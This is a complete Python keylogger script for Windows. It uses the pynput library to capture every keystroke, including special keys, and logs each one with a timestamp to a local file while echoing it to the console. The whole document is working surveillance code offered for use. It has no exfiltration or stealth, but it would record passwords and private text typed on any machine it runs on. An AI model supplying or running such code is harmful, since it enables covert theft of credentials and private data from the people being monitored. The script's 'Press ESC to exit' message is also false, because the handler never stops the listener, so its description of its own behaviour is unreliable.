# Simple Direct Keylogger for Windows
import sys
try:
    from pynput import keyboard
    import logging
    import os
    from datetime import datetime

    # Set up logging
    log_directory = "logs"
    if not os.path.exists(log_directory):
        os.makedirs(log_directory)

    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    log_file = os.path.join(log_directory, f"simple_keylog_{timestamp}.txt")

    logging.basicConfig(
        filename=log_file,
        level=logging.INFO,
        format='%(asctime)s - %(message)s',
        datefmt='%Y-%m-%d %H:%M:%S'
    )

    def on_press(key):
        try:
            logging.info(f"KEY_PRESSED: {key.char}")
            print(f"Key pressed: {key.char}")
        except AttributeError:
            # Special keys (ctrl, alt, etc.)
            logging.info(f"SPECIAL_KEY: {key}")
            print(f"Special key: {key}")

    def main():
        print("Simple Keylogger Started")
        print(f"Logging to: {log_file}")
        print("Press ESC to exit")
        
        # Start the keylogger
        with keyboard.Listener(on_press=on_press) as listener:
            listener.join()

    if __name__ == "__main__":
        main()
except ImportError:
    print("pynput library not found. Install with: pip install pynput")
    input("Press Enter to exit...")
except Exception as e:
    print(f"Error: {e}")
    input("Press Enter to exit...")
